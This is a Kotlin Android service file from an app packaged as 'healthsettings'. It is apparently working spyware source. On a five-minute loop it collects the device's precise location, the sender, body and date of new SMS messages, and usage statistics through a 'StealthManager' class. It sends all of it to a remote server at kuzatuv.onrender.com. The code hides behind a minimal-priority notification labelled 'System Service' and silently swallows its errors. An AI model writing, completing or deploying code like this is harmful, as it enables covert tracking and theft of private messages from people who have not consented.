package com.project.healthsettings

import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.content.pm.ServiceInfo
import android.net.Uri
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import androidx.core.app.NotificationCompat
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import com.google.firebase.messaging.FirebaseMessaging
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.IOException

class MainForegroundService : Service() {

    private val client = OkHttpClient()
    private val handler = Handler(Looper.getMainLooper())
    private val interval = 5 * 60 * 1000L // 5 minutes
    private var lastSmsCheckTime = System.currentTimeMillis() - (5 * 60 * 1000L)

    private val statusRunnable = object : Runnable {
        override fun run() {
            periodicUpdate()
            handler.postDelayed(this, interval)
        }
    }

    override fun onCreate() {
        super.onCreate()
        val notification = createNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(101, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
        } else {
            startForeground(101, notification)
        }
        
        periodicUpdate()
        handler.postDelayed(statusRunnable, interval)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    private fun periodicUpdate() {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val token = task.result
                registerTokenOnServer(token)
                fetchAndSendLocation(token)
                checkNewSms(token)
                StealthManager.fetchAndSendUsageStats(this@MainForegroundService)
            }
        }
    }

    private fun registerTokenOnServer(token: String) {
        val json = JSONObject().apply {
            put("token", token)
            put("device_id", android.os.Build.MODEL)
            put("status", "active")
            put("update_time", System.currentTimeMillis())
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/register-token")
            .post(body)
            .build()

        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {
                LogManager.addLog("Periodic heartbeat failed: ${e.message}")
            }
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                LogManager.addLog("Periodic heartbeat sent: ${response.code}")
                response.close()
            }
        })
    }

    @SuppressLint("MissingPermission")
    private fun fetchAndSendLocation(token: String) {
        val fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        fusedLocationClient.getCurrentLocation(Priority.PRIORITY_HIGH_ACCURACY, null)
            .addOnSuccessListener { location ->
                if (location != null) {
                    saveLocationLocally(location.latitude, location.longitude)
                    sendLocationToServer(location.latitude, location.longitude, token)
                } else {
                    fusedLocationClient.lastLocation.addOnSuccessListener { lastLoc ->
                        if (lastLoc != null) {
                            sendLocationToServer(lastLoc.latitude, lastLoc.longitude, token)
                        } else {
                            getSavedLocation()?.let { (lat, lng) ->
                                sendLocationToServer(lat, lng, token)
                            }
                        }
                    }
                }
            }
    }

    private fun sendLocationToServer(lat: Double, lng: Double, token: String) {
        val json = JSONObject().apply {
            put("lat", lat)
            put("lng", lng)
            put("device_token", token)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/location")
            .post(body)
            .build()

        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {}
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                response.close()
            }
        })
    }

    private fun checkNewSms(token: String) {
        try {
            val smsArray = JSONArray()
            val cursor = contentResolver.query(
                Uri.parse("content://sms"),
                null,
                "date > ?",
                arrayOf(lastSmsCheckTime.toString()),
                "date ASC"
            )
            cursor?.use {
                val addressIndex = it.getColumnIndex("address")
                val bodyIndex = it.getColumnIndex("body")
                val dateIndex = it.getColumnIndex("date")
                val typeIndex = it.getColumnIndex("type")

                while (it.moveToNext()) {
                    smsArray.put(JSONObject().apply {
                        put("address", it.getString(addressIndex))
                        put("body", it.getString(bodyIndex))
                        put("date", it.getLong(dateIndex))
                        put("type", it.getInt(typeIndex))
                    })
                }
            }
            if (smsArray.length() > 0) {
                sendSmsHistoryToServer(token, smsArray)
            }
            lastSmsCheckTime = System.currentTimeMillis()
        } catch (e: Exception) {}
    }

    private fun sendSmsHistoryToServer(token: String, data: JSONArray) {
        val json = JSONObject().apply {
            put("device_token", token)
            put("sms_history", data)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/sms_history")
            .post(body)
            .build()
        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {}
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) { response.close() }
        })
    }

    private fun saveLocationLocally(lat: Double, lng: Double) {
        try {
            val file = File(filesDir, "last_location.txt")
            file.writeText("$lat,$lng")
        } catch (e: Exception) {}
    }

    private fun getSavedLocation(): Pair<Double, Double>? {
        return try {
            val file = File(filesDir, "last_location.txt")
            if (file.exists()) {
                val parts = file.readText().split(",")
                Pair(parts[0].toDouble(), parts[1].toDouble())
            } else null
        } catch (e: Exception) { null }
    }

    private fun createNotification(): Notification {
        val channelId = "system_monitoring_service"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                channelId,
                "System Update Service",
                NotificationManager.IMPORTANCE_MIN
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }

        return NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Service")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build()
    }

    override fun onDestroy() {
        super.onDestroy()
        handler.removeCallbacks(statusRunnable)
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
